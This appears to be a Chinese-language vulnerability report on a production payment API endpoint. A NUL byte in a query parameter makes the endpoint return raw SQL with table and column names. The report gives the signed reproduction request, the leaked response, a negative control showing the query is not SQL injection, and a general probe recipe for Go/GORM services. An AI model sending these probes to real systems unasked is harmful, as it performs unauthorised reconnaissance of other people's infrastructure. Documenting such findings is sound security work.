# openapi /v2/acquiring/subscription/invoice/checkout —— NUL 字节触发未包装 pq 错误，回显 subscription_invoice 全表 SELECT

## 一、前置条件

1. 一个已注册商户的 Ed25519 API Key（本目标实测所用 Key 权限：`order.create` / `order.query`）。
2. 请求按 **INFINI-OPENAPI-V2 七段规范**签名，规范公开于
   `https://developer.infini.money/_spec/apis/acquiring.json`（文档站公开披露，可零成本拿到全部端点与参数）。
3. 目标：`https://openapi.infini.money`（生产）。

## 二、请求头

```
X-API-Key-ID: <API_KEY_ID>
X-API-Timestamp: <unix 秒>
X-API-Nonce: <16 字节 base64url 随机值，每次新生成>
Digest: SHA-256=<base64(sha256(空 body))>
Authorization: Ed25519 signature="<按七段规范签名后的 base64>"
```

## 三、复现请求

```
GET /v2/acquiring/subscription/invoice/checkout?subscription_id=%00&invoice_no=y HTTP/1.1
Host: openapi.infini.money
X-API-Key-ID: <API_KEY_ID>
X-API-Timestamp: <unix 秒>
X-API-Nonce: <16 字节 base64url>
Digest: SHA-256=<base64(sha256(空 body))>
Authorization: Ed25519 signature="<签名>"
```

把 `%00` 换到另一个参数同样触发（`invoice_no=%00`）。

## 四、命中回显

```
HTTP/2 200

{"code":52,"message":"failed to query invoice: SELECT \"id\",\"invoice_no\",\"subscription_id\",\"merchant_id\",\"order_id\",\"period_start\",\"period_end\",\"amount\",\"currency\",\"status\",\"sent_at\",\"due_at\",\"paid_at\",\"payment_link\",\"created_at\",\"updated_at\",\"email_sent\" FROM \"subscription_invoice\" WHERE \"invoice_no\"='y' AND \"subscription_id\"='\u0000' AND \"merchant_id\"='<MERCHANT_ID>' LIMIT 1: pq: invalid byte sequence for encoding \"UTF8\": 0x00","data":null}
```

泄露内容：

- 表名 `subscription_invoice`
- 17 个列名及列顺序（含资金相关 `amount` / `currency` / `status` / `paid_at` / `payment_link`）
- ORM 生成的查询与 WHERE 拼接形态（`AND "merchant_id"='<uuid>'`）
- PostgreSQL 驱动原始错误 `pq: invalid byte sequence for encoding "UTF8": 0x00`

## 五、判据

**成立**：HTTP 200 + `code:52`，`message` 中出现完整 `SELECT ... FROM "..." WHERE ... LIMIT 1: pq: ...`，列名以双引号包裹。

**参数化确认（必做阴性对照）**：

```
GET /v2/acquiring/subscription/invoice/checkout?subscription_id=<他组织已知合法 uuid>&invoice_no=<他组织已知 invoice_no>
→ HTTP/2 200 {"code":65,"message":"invoice not found","data":null}
```

本组织另一组合法参数同样返回 `code 65`。结论：查询为参数化，WHERE 内强制 `merchant_id`，跨租户不可读，影响面仅为错误信息泄露（不是 SQL 注入，也不是 IDOR）。若对照时反而返回了他人数据，则升级为越权，应按 IDOR 另立条目。

## 六、影响与价值

- 仅信息泄露：后端表结构、列顺序、查询拼接形态、自身 merchant_id 泄露。
- 对后续渗透的价值：低成本摸清资金域数据模型（账单/订阅/支付链接字段），为其它端点的参数探测、跨端点 IDOR 对照、以及判断“某列是否可被业务参数影响”提供样本。
- 该端点为**文档站新披露、此前从未测试**的路径；同类泄漏在 orders / payment_links 相关端点上已出现过，属同一错误脱敏缺陷的重复面。

## 七、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 401 / 403 / 签名错误 | 七段拼接顺序或大小写错；Digest 的 base64 填充被吞；Nonce 复用；时间戳偏差超容差 |
| 404 / 405 | 端点未上线，或该 Key 无对应权限（文档披露 ≠ 生产已发布） |
| 200 + code 65 | 参数被正常处理，NUL 未被透传到驱动；换另一个字符串参数再试 |
| 200 但无 SQL | 该服务已做错误包装（`failed to query invoice` 后无冒号内容），说明已脱敏 |

## 八、泛化：Go/GORM + pq 服务的错误脱敏缺失探针

看到响应里出现 `pq: ` 或 `ERROR: ...` 时，优先用三个零成本探针打任意字符串/ID 参数，看错误是否被原样包装：

1. NUL 字节 `%00` → `pq: invalid byte sequence for encoding "UTF8": 0x00`
2. 非法 UTF-8 字节 `%ff` → 同类编码错误
3. 类型不匹配（uuid 列传非 UUID）→ `pq: invalid input syntax for type uuid`

触发条件很常见：handler 里写成 `fmt.Errorf("failed to query xxx: %w", err)` 再整体塞进 `message` 返回，GORM 生成的 SQL 原文就随错误一起吐给客户端。新上线的端点最容易漏掉这层错误脱敏 —— 因此正确顺序是：**先从公开 spec 找新端点 → 再用最便宜的非法输入测错误包装**。
